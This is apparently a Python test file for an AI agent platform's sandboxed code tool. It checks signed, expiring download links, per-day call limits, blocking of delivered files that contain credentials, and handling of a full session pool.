    assert f["path"].startswith(f"/v1/files/{f['id']}?e=") and f["expiresAt"] > time.time()
    told = str(env.script.seen[-1][1][-1])
    assert "Vendite.xlsx: given to the person" in told and "fake.pdf: not given" in told
    assert "do not paste their content" in told
    # The prompt explains files and figures from tools.
    assert "fromTool" in str(env.script.seen[0][1][0])

    r = await env.client.get("/agent" + f["path"])
    assert r.status_code == 200 and r.content == XLSX
    assert r.headers["content-disposition"].startswith('attachment; filename="Vendite.xlsx"')
    assert r.headers["x-content-type-options"] == "nosniff"
    assert "sandbox" in r.headers["content-security-policy"]
    assert "no-store" in r.headers["cache-control"]

    # A changed signature, expiry or id does not open it.
    q = parse_qs(urlsplit(f["path"]).query)
    e, s = q["e"][0], q["s"][0]
    for bad in (
        f"/v1/files/{f['id']}?e={e}&s={'0' * len(s)}",
        f"/v1/files/{f['id']}?e={int(e) + 1}&s={s}",
        f"/v1/files/{f['id']}?e={int(time.time()) - 5}&s={s}",
    ):
        assert (await env.client.get("/agent" + bad)).status_code == 403
    assert (await env.client.get(f"/agent/v1/files/nope?e={e}&s={s}")).status_code == 404

    # A fresh link through the session; another person's or conversation's token gets nothing.
    r = await env.client.post(
        f"/agent/v1/session/files/{f['id']}/link",
        headers={"Authorization": f"Bearer {tok['token']}", "Origin": "http://app.test"},
    )
    assert r.status_code == 200 and r.json()["id"] == f["id"] and r.json()["path"] != ""
    for other in (await env.token("u2"), await env.token()):
        r = await env.client.post(
            f"/agent/v1/session/files/{f['id']}/link",
            headers={"Authorization": f"Bearer {other['token']}", "Origin": "http://app.test"},
        )
        assert r.status_code == 404
    # A person's own attachment route never serves it.
    r = await env.client.get(
        f"/agent/v1/session/attachments/{f['id']}",
        headers={"Authorization": f"Bearer {tok['token']}", "Origin": "http://app.test"},
    )
    assert r.status_code == 404

    async with env.svc.db.session() as s:
        row = (await s.execute(sa.select(m.Attachment))).scalars().one()
    assert row.origin == "agent" and row.session_id == conv and row.subject == "u1"

    # Trace and usage like any sandbox call.
    async with env.svc.db.session() as s:
        usage = (
            (await s.execute(sa.select(m.UsageRecord).where(m.UsageRecord.kind == "code")))
            .scalars()
            .all()
        )
    assert len(usage) == 1 and usage[0].model == "azure:container-apps-sessions"

    # Deleting the conversation deletes the file and ends the sandbox session.
    await env.settled(conv)
    r = await env.client.delete(
        f"/agent/v1/conversations/{conv}",
        params={"subject": "u1"},
        headers={"Authorization": f"Bearer {env.server_key}"},
    )
    assert r.status_code == 200, r.text
    assert fake.ended[0] == call["session"] and len(fake.ended) == 2  # code_run's, skill_run's
    r = await env.client.get("/agent" + f["path"])
    assert r.status_code == 404


async def test_a_file_stays_in_the_conversation_and_gets_a_fresh_link(env: Env) -> None:
    """A reloaded conversation shows the file where it was, without the link that has expired."""
    fake = FakeKept()
    await _enable(env, fake, **FILES)
    env.script.add("function:primary", [Tool("code_run", {"code": "make()"})], ["Ecco il file."])
    tok = await env.token()
    await env.chat(tok["token"], text="fammi un excel")
    await env.settled(tok["conversationId"])
    auth = {"Authorization": f"Bearer {tok['token']}", "Origin": "http://app.test"}
    r = await env.client.get("/agent/v1/session/conversation", headers=auth)
    assert r.status_code == 200, r.text
    # The parts in the order they were shown: the call, its file, then the answer's text.
    shown = [e for x in r.json()["messages"] if x["role"] == "assistant" for e in x["events"]]
    kinds = [e["type"] for e in shown]
    assert "file" in kinds and kinds.index("file") < kinds.index("text"), kinds
    stored = next(e["file"] for e in shown if e["type"] == "file")
    # What the card needs, never the signed link (a credential that expires).
    assert set(stored) == {"id", "name", "mediaType", "size"}
    assert stored["name"] == "Vendite.xlsx" and stored["size"] == len(XLSX)
    assert "/v1/files/" not in r.text
    # Clicking it asks for a fresh link: the file downloads.
    r = await env.client.post(f"/agent/v1/session/files/{stored['id']}/link", headers=auth)
    assert r.status_code == 200, r.text
    got = await env.client.get("/agent" + r.json()["path"])
    assert got.status_code == 200 and got.content == XLSX


async def test_a_kept_file_keeps_its_id_under_masking_and_no_link_is_stored(
    env: Env, monkeypatch: pytest.MonkeyPatch
) -> None:
    """pii.history masks the name like any text, never the id a fresh link is asked with."""
    from evokai.guard import pii

    monkeypatch.setattr(pii, "_DECLARED", {})  # the identifier below is this test's only
    app = await env.svc.store.applications.get(env.app_id)
    assert app is not None
    hexes = {"name": "ticket", "label": "TICKET", "match": [{"pattern": r"[0-9a-f]{8}"}]}
    await env.svc.store.applications.update(
        env.app_id, defaults={**(app.defaults or {}), "identifiers": [hexes]}
    )
    r = await env.client.put(
        "/agent/v1/admin/security", json={"modes": {"pii.history": "enforce"}}, headers=_adm(env)
    )
    assert r.status_code == 200, r.text
    fake = FakeKept(delivered=[OutputFile("Report 1a2b3c4d.xlsx", "application/x", data=XLSX)])
    await _enable(env, fake, **FILES)
    env.script.add("function:primary", [Tool("code_run", {"code": "make()"})], ["Ecco il file."])
    tok = await env.token()
    live = await env.chat(tok["token"], text="fammi un excel")
    (made,) = [e["file"] for e in live if e["type"] == "file"]
    await env.settled(tok["conversationId"])
    auth = {"Authorization": f"Bearer {tok['token']}", "Origin": "http://app.test"}
    r = await env.client.get("/agent/v1/session/conversation", headers=auth)
    stored = next(
        e["file"] for x in r.json()["messages"] for e in x["events"] if e["type"] == "file"
    )
    assert stored["id"] == made["id"] and stored["name"] == "Report [TICKET].xlsx"
    r = await env.client.post(f"/agent/v1/session/files/{stored['id']}/link", headers=auth)
    assert r.status_code == 200, r.text
    # The events kept for a reconnecting client carry no link either: it asks for one.
    r = await env.client.get("/agent/v1/session/events", params={"after": 0}, headers=auth)
    assert r.status_code == 200, r.text
    assert "file" in r.text and "/v1/files/" not in r.text and "expiresAt" not in r.text


async def test_a_conversation_gone_by_its_time_to_live_ends_its_sandbox_sessions(env: Env) -> None:
    from tests.test_conversation_ttl import _age, _ttl

    fake = FakeKept()
    await _enable(env, fake)
    env.script.add("function:primary", [Tool("code_run", {"code": "a"})], ["ok"])
    used = await env.token()
    await env.chat(used["token"], text="calcola")
    env.script.add("function:primary", ["ciao"])
    plain = await env.token("u2")
    await env.chat(plain["token"], text="ciao")
    for conv in (used["conversationId"], plain["conversationId"]):
        await env.settled(conv)
    await _ttl(env, 7)
    for conv in (used["conversationId"], plain["conversationId"]):
        await _age(env, conv, 8)
    ender = env.svc.code.ender(env.svc.keyring)
    assert await env.svc.store.sessions.purge_expired(end_sandboxes=ender) == 2
    # Only the conversation that used the sandbox: both its sessions (code_run's, skill_run's).
    expected = {
        sandbox_session_id(env.svc.keyring, env.app_id, "u1", used["conversationId"], purpose)
        for purpose in SESSION_PURPOSES
    }
    assert set(fake.ended) == expected and len(fake.ended) == 2


async def test_no_files_unless_the_agent_and_the_sandbox_give_them(env: Env) -> None:
    fake = FakeKept()
    await _enable(env, fake)  # code on, files off
    env.script.add("function:primary", [Tool("code_run", {"code": "make()"})], ["ok"])
    events = await env.chat((await env.token())["token"], text="go")
    assert not [e for e in events if e["type"] == "file"]
    assert "deliver" not in fake.calls[0] and "session" in fake.calls[0]

    plain = FakeKept(keeps_sessions=False, delivers_files=False)
    await _enable(env, plain, **FILES)
    env.script.add("function:primary", [Tool("code_run", {"code": "make()"})], ["ok"])
    events = await env.chat((await env.token())["token"], text="go")
    assert not [e for e in events if e["type"] == "file"] and plain.calls[0].keys() == {
        "code",
        "files",
    }


def test_the_pages_of_a_list_are_one_file() -> None:
    def page(offset: int, rows: list[int], nxt: int | None) -> str:
        return json.dumps({
            "total": 5,
            "offset": offset,
            "nextOffset": nxt,
            "rows": [{"contract": f"C{n}", "amount": n * 10.5} for n in rows],
            "page": f"/list?offset={offset}",
        })

    results = [
        ("registry_list", page(0, [1, 2], 2)),
        ("stock_report", json.dumps({"rows": [{"contract": "X"}]})),
        ("registry_list", page(2, [3, 4], 4)),
        # A page that overlaps the one before (the list moved under it), and the last one.
        ("registry_list", page(3, [4, 5], None)),
    ]

    def one(**f: Any) -> Any:
        out = parse_files([{"name": "contracts.json", "fromTool": "registry_list", **f}], results)
        return out if isinstance(out, str) else json.loads(out[0][1])

    joined = one(calls=[1, 2, 3])
    assert [r["contract"] for r in joined["rows"]] == ["C1", "C2", "C3", "C4", "C5"]
    assert joined["rows"][4]["amount"] == pytest.approx(52.5)
    # The other keys as the last call returned them: no next page.
    assert joined["total"] == 5 and joined["nextOffset"] is None and joined["offset"] == 3
    # In the order asked, and one call alone is that call's result as it was.
    assert [r["contract"] for r in one(calls=[3, 1])["rows"]] == ["C4", "C5", "C1", "C2"]
    assert one(calls=[2]) == json.loads(results[2][1])
    # Rows repeated inside one page are the data's own, and stay.
    twice = [("t", json.dumps([{"a": 1}, {"a": 1}])), ("t", json.dumps([{"a": 1}, {"a": 2}]))]
    out = parse_files([{"name": "t.json", "fromTool": "t", "calls": [1, 2]}], twice)
    assert not isinstance(out, str) and json.loads(out[0][1]) == [{"a": 1}, {"a": 1}, {"a": 2}]
    # A row that repeats away from the boundary between two pages is the data's own.
    rows = [
        ("t", json.dumps({"rows": [{"p": "A", "amt": 10}]})),
        ("t", json.dumps({"rows": [{"p": "B", "amt": 5}, {"p": "A", "amt": 10}]})),
    ]
    out = parse_files([{"name": "t.json", "fromTool": "t", "calls": [1, 2]}], rows)
    assert not isinstance(out, str) and len(json.loads(out[0][1])["rows"]) == 3
    # A page read again after another one is not at a boundary: it stays.
    assert _join_lists([[1, 2], [3, 4], [1, 2]]) == [1, 2, 3, 4, 1, 2]
    # The overlap is found in linear time, whatever the rows.
    started = time.perf_counter()
    assert len(_join_lists([[1] * 100_000, [*([1] * 99_999), 2]])) == 100_001
    assert time.perf_counter() - started < 5
    # The same page read twice is one page.
    same = parse_files([{"name": "t.json", "fromTool": "t", "calls": [2, 2]}], rows)
    assert isinstance(same, str)  # a call listed twice is a mistake
    again = [*rows, rows[1]]
    out = parse_files([{"name": "t.json", "fromTool": "t", "calls": [2, 3]}], again)
    assert not isinstance(out, str) and len(json.loads(out[0][1])["rows"]) == 2
    both = one(call=1, calls=[1, 2])
    assert isinstance(both, str) and "not both" in both
    big = [
        ("t", json.dumps({"rows": ["x" * 600_000]})),
        ("t", json.dumps({"rows": ["y" * 600_000]})),
    ]
    large = parse_files([{"name": "t.json", "fromTool": "t", "calls": [1, 2]}], big)
    assert isinstance(large, str) and "too long for one document" in large
    # Only this turn's calls of that tool: never another tool's, never a call that was not made.
    missing = one(calls=[1, 4])
    assert isinstance(missing, str) and "called 3 time(s)" in missing and "every page" in missing
    ran = parse_files([{"name": "x.json", "fromTool": "code_run", "calls": [1, 2]}], results)
    assert isinstance(ran, str) and "called 0 time(s)" in ran
    for bad in ([], [1, 1], [1, "2"], [True, 2], "all", list(range(1, 30))):
        assert isinstance(one(calls=bad), str), bad
    text = [("t", "not json"), ("t", "[1]")]
    assert "not JSON" in str(parse_files([{"name": "a", "fromTool": "t", "calls": [1, 2]}], text))
    mixed = [("t", json.dumps({"rows": [1]})), ("t", json.dumps({"items": [2]}))]
    assert "no list in common" in str(
        parse_files([{"name": "a", "fromTool": "t", "calls": [1, 2]}], mixed)
    )


async def test_figures_come_from_tools_never_typed(env: Env) -> None:
    fake = FakeKept()
    env.mcp.extra = {"revenue": 1234567.89}
    await _enable(env, fake, **FILES)
    env.script.add(
        "function:primary",
        [Tool("orders_month", {"period": "2026-11"}, "t1")],
        [Tool("code_run", {"code": "rows = [1234567.89]"}, "c1")],
        [
            Tool(
                "code_run",
                {"code": "load()", "files": [{"name": "m.json", "fromTool": "orders_month"}]},
                "c2",
            )
        ],
        ["fatto"],
    )
    await env.chat((await env.token())["token"], text="excel")
    assert len(fake.calls) == 1  # the typed figure never reached the sandbox
    name, text = fake.calls[0]["files"][0]
    assert name == "m.json" and json.loads(text)["revenue"] == pytest.approx(1234567.89)
    refused = str(env.script.seen[2][1][-1])
    assert "1234567.89" in refused and "fromTool" in refused


async def test_a_turn_passes_every_page_of_a_list_in_one_file(env: Env) -> None:
    fake = FakeKept()
    env.mcp.extra = {"rows": [{"contract": "C1"}, {"contract": "C2"}]}
    await _enable(env, fake, **FILES)
    env.script.add(
        "function:primary",
        [Tool("orders_month", {"period": "2026-11"}, "t1")],
        [Tool("orders_month", {"period": "2026-11", "offset": 2}, "t2")],
        [
            Tool(
                "code_run",
                {
                    "code": "load()",
                    "files": [{"name": "o.json", "fromTool": "orders_month", "calls": [1, 2]}],
                },
                "c1",
            )
        ],
        ["fatto"],
    )
    await env.chat((await env.token())["token"], text="excel")
    assert len(fake.calls) == 1
    name, text = fake.calls[0]["files"][0]
    # The same rows on both pages: kept once.
    assert name == "o.json" and json.loads(text)["rows"] == env.mcp.extra["rows"]


async def test_a_figure_written_for_the_reader_is_not_typed_data(env: Env) -> None:
    fake = FakeKept()
    env.mcp.extra = {"margin": 28299.65}
    await _enable(env, fake, **FILES)
    env.script.add(
        "function:primary",
        [Tool("orders_month", {"period": "2026-11"}, "t1")],
        [Tool("code_run", {"code": "notes = 'Il margine di novembre è 28.299,65 €.'"}, "c1")],
        [Tool("code_run", {"code": "notes = 'The margin is 28,299.65 EUR.'"}, "c2")],
        [Tool("code_run", {"code": "margin = 28299.65"}, "c3")],
        ["fatto"],
    )
    await env.chat((await env.token())["token"], text="excel")
    assert [c["code"] for c in fake.calls] == [
        "notes = 'Il margine di novembre è 28.299,65 €.'",
        "notes = 'The margin is 28,299.65 EUR.'",
    ]
    refused = str(env.script.seen[4][1][-1])
    assert "28299.65" in refused and "fromTool" in refused


async def test_sandbox_calls_are_limited_per_turn_and_per_day(env: Env) -> None:
    fake = FakeKept()
    await _enable(env, fake, max_calls_per_turn=1, max_calls_per_day=2)
    env.script.add(
        "function:primary",
        [Tool("code_run", {"code": "a"}, "c1")],
        [Tool("code_run", {"code": "b"}, "c2")],
        ["ok"],
    )
    await env.chat((await env.token())["token"], text="go")
    assert len(fake.calls) == 1 and "Limit reached" in str(env.script.seen[2][1][-1])
    for _ in range(2):
        env.script.add("function:primary", [Tool("code_run", {"code": "c"}, "c3")], ["ok"])
        await env.chat((await env.token())["token"], text="go")
    assert len(fake.calls) == 2  # the day's second call ran, the third was refused
    assert "as much as allowed today" in str(env.script.seen[-1][1][-1])


async def test_calls_of_the_day_at_once_never_pass_the_limit_together(env: Env) -> None:
    """The day's count is one statement per call: ten callers at once, a limit of four."""
    import asyncio

    from evokai.db.repositories import Who
    from evokai.sandbox.tool import DAY_COUNTER, take_call_of_the_day

    who = Who(env.app_id, "u1")
    took = await asyncio.gather(*[take_call_of_the_day(env.svc.store, who, 4) for _ in range(10)])
    assert sum(t is not None for t in took) == 4
    assert await take_call_of_the_day(env.svc.store, who, 4) is None
    assert await take_call_of_the_day(env.svc.store, Who(env.app_id, "u2"), 4)  # per person
    assert await take_call_of_the_day(env.svc.store, who, 0) is None
    (row,) = await env.svc.store.capabilities.items(env.app_id, "u1", *DAY_COUNTER)
    assert row.value == "4" and row.expires_at is not None


async def test_a_call_that_never_ran_gives_its_count_back(env: Env) -> None:
    """Only calls that ran use up the day: a sandbox down, or code refused, gives it back."""
    from evokai.sandbox.tool import DAY_COUNTER

    class Down(FakeKept):
        async def run(self, *_: Any, **__: Any) -> Any:
            raise RuntimeError("pool down")

    await _enable(env, Down(), max_calls_per_day=1)
    for _ in range(2):
        env.script.add("function:primary", [Tool("code_run", {"code": "a"})], ["ok"])
        await env.chat((await env.token())["token"], text="calcola")
    told = str(env.script.seen[-1][1][-1])
    assert "not available" in told and "as much as allowed today" not in told
    (row,) = await env.svc.store.capabilities.items(env.app_id, "u1", *DAY_COUNTER)
    assert row.value == "0"


async def test_evaluations_do_not_use_up_anybodys_day(env: Env) -> None:
    from evokai.sandbox.tool import DAY_COUNTER
    from tests.test_evals import put_case, wait_run

    fake = FakeKept()
    await _enable(env, fake, max_calls_per_day=1)
    for i in range(2):
        await put_case(
            env, f"c{i}", input="Calcola", checks=[{"type": "tool_called", "tool": "code_run"}]
        )
    for _ in range(2):
        env.script.add("function:primary", [Tool("code_run", {"code": "a"})], ["ok"])
    start = await env.client.post(
        "/agent/v1/admin/agents/helper/evals/runs", json={}, headers=_adm(env)
    )
    run = await wait_run(env, start.json()["runId"])
    assert [c["results"][run["version"]]["passed"] for c in run["cases"]] == [True, True]
    assert len(fake.calls) == 2  # past a day of 1: an evaluation counts against nobody's day
    async with env.svc.db.session() as s:
        q = sa.select(m.CapabilityRecord).where(m.CapabilityRecord.capability == DAY_COUNTER[0])
        assert (await s.execute(q)).scalars().all() == []


async def test_a_file_is_read_as_an_answer_would_be(env: Env) -> None:
    leaky = "id,key\n1," + AWS_KEY + "\n"
    fake = FakeKept(delivered=[OutputFile("keys.csv", "text/csv", data=leaky.encode())])
    await _enable(env, fake, **FILES)
    env.script.add("function:primary", [Tool("code_run", {"code": "c"})], ["ok"])
    events = await env.chat((await env.token())["token"], text="go")
    assert not [e for e in events if e["type"] == "file"]
    told = str(env.script.seen[-1][1][-1])
    assert "keys.csv: not given (it holds a secret or credential)" in told
    async with env.svc.db.session() as s:
        ev = (await s.execute(sa.select(m.SecurityEvent))).scalars().all()
        kept = (await s.execute(sa.select(m.Attachment))).scalars().all()
    assert any(e.control == "output.secrets" and e.action == "blocked" for e in ev)
    assert kept == []


def test_code_run_and_skill_run_never_share_a_session() -> None:
    keyring = SimpleNamespace(hash_key="k")
    code = sandbox_session_id(keyring, "a", "u", "c")
    skill = sandbox_session_id(keyring, "a", "u", "c", "skill")
    assert code != skill and skill.startswith("evokai-") and len(skill) == len(code)


async def test_a_server_run_counts_against_the_persons_day(env: Env) -> None:
    fake = FakeKept()
    await _enable(env, fake)
    body = {
        "name": "analyst",
        "model": "function:primary",
        "channels": ["server"],
        "instructions": "Analyse.",
        "code": {"enabled": True, "max_calls_per_day": 1},
    }
    r = await env.client.put("/agent/v1/admin/agents/analyst", json=body, headers=_adm(env))
    assert r.status_code == 200, r.text
    for _ in range(2):
        env.script.add("function:primary", [Tool("code_run", {"code": "c"})], ["ok"])
        r = await env.client.post(
            "/agent/v1/agents/analyst/run",
            json={"input": "go"},
            headers={"Authorization": f"Bearer {env.server_key}"},
        )
        assert r.status_code == 200, r.text
    assert len(fake.calls) == 1
    assert "as much as allowed today" in str(env.script.seen[-1][1][-1])


async def test_a_session_hour_is_charged_once_per_session(env: Env) -> None:
    fake = FakeKept()
    env.svc.settings.code_usd_per_session_hour = 0.03
    await _enable(env, fake)
    tok = await env.token()
    env.script.add(
        "function:primary",
        [Tool("code_run", {"code": "a"}, "c1")],
        [Tool("code_run", {"code": "b"}, "c2")],
        ["ok"],
    )
    await env.chat(tok["token"], text="go")
    async with env.svc.db.session() as s:
        costs = sorted(
            (
                await s.execute(
                    sa.select(m.UsageRecord.cost_micro_usd).where(m.UsageRecord.kind == "code")
                )
            )
            .scalars()
            .all()
        )
    assert costs == [0, 30_000]


@pytest.mark.skipif(
    not os.environ.get("EVOKAI_LIVE_SESSIONS"), reason="EVOKAI_LIVE_SESSIONS=<pool endpoint>"
)
async def test_live_session_pool() -> None:  # pragma: no cover
    sandbox = it.ContainerAppsInterpreter(os.environ["EVOKAI_LIVE_SESSIONS"])
    ident = "evokai-live-" + os.urandom(8).hex()
    code = (
        "import openpyxl\nwb = openpyxl.Workbook()\n"
        "wb.active['A1'] = float(open('input/n.txt').read())\n"
        "wb.save('output/n.xlsx'); print('ok')"
    )
    try:
        out = await sandbox.run(
            code, [("n.txt", "1234.5")], timeout=120, session=ident, deliver=POLICY
        )
        assert not out.error, out.stderr
        assert [f.name for f in out.delivered] == ["n.xlsx"]
        assert fl.checked_kind("n.xlsx", out.delivered[0].data or b"", POLICY) == "xlsx"
    finally:
        await sandbox.end(ident)


def test_an_application_enables_standard_skills_by_name(tmp_path: Path) -> None:
    from evokai.agents.bootstrap import _skills
    from evokai.core.errors import ConfigError

    p = tmp_path / "app.yaml"
    skills = {s.name: s for s in _skills(p, {"standard_skills": ["excel", "pdf"]})}
    assert set(skills) == {"excel", "pdf"}
    paths = {f.path for f in skills["excel"].files}
    assert {"scripts/build.py", "scripts/evokai_docs.py", "scripts/inspect_input.py"} <= paths
    with pytest.raises(ConfigError, match="no standard skill"):
        _skills(p, {"standard_skills": ["nope"]})


# A full pool: the pool's own answer, then what the engine does with it.


class FullPool(RunningPool):
    """A pool with room for ``room`` sessions: a request that would allocate one more answers 429,
    as the live pool does at its ``maxConcurrentSessions``."""

    def __init__(self, root: Path, room: int) -> None:
        super().__init__(root)
        self.room = room

    async def __call__(self, request: httpx.Request) -> httpx.Response:
        ident = request.url.params.get("identifier", "")
        alive = [d.name for d in self.root.iterdir() if d.is_dir()]
        if request.method != "DELETE" and ident not in alive and len(alive) >= self.room:
            self.requests.append(request)
            return httpx.Response(429, text="session pool is full")
        return await super().__call__(request)


async def test_a_full_pool_is_said_as_such_and_never_as_a_failed_run(tmp_path: Path) -> None:
    pool = FullPool(tmp_path, room=1)
    sandbox = it.ContainerAppsInterpreter(POOL, http=pool.client(), token=_token)
    kept = "evokai-" + "a" * 48
    out = await sandbox.run("print(1)", [], timeout=60, session=kept)
    assert not out.error and out.new_session
    with pytest.raises(it.PoolFull):
        await sandbox.run("print(2)", [], timeout=60, session="evokai-" + "b" * 48)
    with pytest.raises(it.PoolFull):
        await sandbox.run("print(3)", [], timeout=60)  # a throwaway session, the same
    # Nothing was allocated, so nothing is deleted; the kept session still works.
    assert not any(r.method == "DELETE" for r in pool.requests)
    again = await sandbox.run("print(4)", [], timeout=60, session=kept)
    assert not again.error and not again.new_session


@dataclass
class FakeFull(FakeKept):
    """A kept-session pool with room for ``room`` sessions (the pool answers 429 past it)."""

    room: int = 1
    refused: int = 0

    async def run(self, code: str, files: list[Any], *, timeout: float, **kw: Any) -> Execution:
        session = kw.get("session")
        if session not in self.started and len(self.started) >= self.room:
            self.refused += 1
            raise it.PoolFull("session pool: HTTP 429")
        return await super().run(code, files, timeout=timeout, **kw)

    async def end(self, session: str) -> bool:
        await super().end(session)
        live = session in self.started
        self.started.discard(session)
        return live


async def _age_code_use(env: Env, minutes: int = 5) -> None:
    """Move every sandbox use so far a few minutes back (past the floor for recent use)."""
    async with env.svc.db.session() as s:
        u = m.UsageRecord
        rows = (await s.execute(sa.select(u).where(u.kind == "code"))).scalars().all()
        for r in rows:
            r.created_at = r.created_at - timedelta(minutes=minutes)
        await s.commit()


async def _code_rows(env: Env) -> list[tuple[str, str | None, int]]:
    async with env.svc.db.session() as s:
        q = sa.select(m.UsageRecord.subject, m.UsageRecord.session_id, m.UsageRecord.cost_micro_usd)
        rows = (await s.execute(q.where(m.UsageRecord.kind == "code"))).all()
    return [tuple(r) for r in rows]  # type: ignore[misc]


async def test_a_full_pool_frees_the_persons_oldest_session_and_tries_once_more(
    env: Env,
) -> None:
    from evokai.sandbox.tool import POOL_FULL

    fake = FakeFull(room=2)
    env.svc.settings.code_usd_per_session_hour = 0.03
    await _enable(env, fake)
    keyring = env.svc.engine.keyring
    convs = []
    # Another person's conversation, then two of u1's: the pool is full.
    for subject in ("u2", "u1"):
        tok = await env.token(subject)
        env.script.add("function:primary", [Tool("code_run", {"code": "a"})], ["ok"])
        await env.chat(tok["token"], text="go")
        convs.append((subject, tok["conversationId"]))
    await _age_code_use(env)
    tok = await env.token("u1")
    env.script.add("function:primary", [Tool("code_run", {"code": "b"})], ["ok"])
    await env.chat(tok["token"], text="go")
    told = str(env.script.seen[-1][1][-1])
    assert POOL_FULL not in told and "done" in told  # it ran, after one refusal
    assert fake.refused == 1
    # Only u1's own older conversation lost its sessions (both purposes): never u2's.
    older = convs[1][1]
    assert sorted(fake.ended) == sorted(
        sandbox_session_id(keyring, env.app_id, "u1", older, p) for p in SESSION_PURPOSES
    )
    # One hour for each session that started, none for the refusal.
    rows = await _code_rows(env)
    assert sorted(c for _, _, c in rows) == [30_000, 30_000, 30_000]


async def test_a_full_pool_tells_the_model_once_and_gives_the_call_back(env: Env) -> None:
    from evokai.sandbox.tool import DAY_COUNTER, POOL_FULL

    fake = FakeFull(room=1)
    await _enable(env, fake, max_calls_per_day=5)
    other = await env.token("u2")
    env.script.add("function:primary", [Tool("code_run", {"code": "a"})], ["ok"])
    await env.chat(other["token"], text="go")  # u2 holds the only session
    tok = await env.token("u1")
    env.script.add(
        "function:primary",
        [Tool("code_run", {"code": "b"}, "c1")],
        [Tool("code_run", {"code": "c"}, "c2")],
        ["ok"],
    )
    events = await env.chat(tok["token"], text="go")
    assert fake.refused == 1 and fake.ended == []  # u1 had nothing of their own to free
    first, second = (str(env.script.seen[i][1][-1]) for i in (-2, -1))
    assert POOL_FULL in first and "try again in a few minutes" in first
    assert "still busy" in second and "skill_run" in second  # not tried again in this turn
    assert [e["status"] for e in events if e["type"] == "tool"] == ["start", "error"]
    # Nothing ran for u1: no usage, and the day's count is given back.
    assert [r[0] for r in await _code_rows(env)] == ["u2"]
    rows = await env.svc.store.capabilities.items(env.app_id, "u1", *DAY_COUNTER)
    assert [r.value for r in rows] == ["0"]


async def test_a_second_full_pool_frees_the_next_live_session(env: Env) -> None:
    from evokai.sandbox.tool import POOL_FULL

    fake = FakeFull(room=2)
    await _enable(env, fake)
    ran = []
    # u1 fills the pool with conversations A and B; C frees A; D must free B, not A again.
    for code in ("a", "b", "c", "d"):
        await _age_code_use(env, minutes=1)
        tok = await env.token("u1")
        env.script.add("function:primary", [Tool("code_run", {"code": code})], ["ok"])
        await env.chat(tok["token"], text="go")
        ran.append(POOL_FULL not in str(env.script.seen[-1][1][-1]))
    assert ran == [True, True, True, True]
    assert fake.refused == 2 and len(fake.started) == 2


async def test_a_conversation_used_moments_ago_keeps_its_session(env: Env) -> None:
    from evokai.sandbox.tool import POOL_FULL

    fake = FakeFull(room=1)
    await _enable(env, fake)
    tok = await env.token("u1")
    env.script.add("function:primary", [Tool("code_run", {"code": "a"})], ["ok"])
    await env.chat(tok["token"], text="go")
    # The same person's other conversation, a moment later (the first may be mid-turn on
    # another replica, between two calls): its session is not taken.
    tok = await env.token("u1")
    env.script.add("function:primary", [Tool("code_run", {"code": "b"})], ["ok"])
    await env.chat(tok["token"], text="go")
    assert POOL_FULL in str(env.script.seen[-1][1][-1])
    assert fake.ended == [] and fake.refused == 1
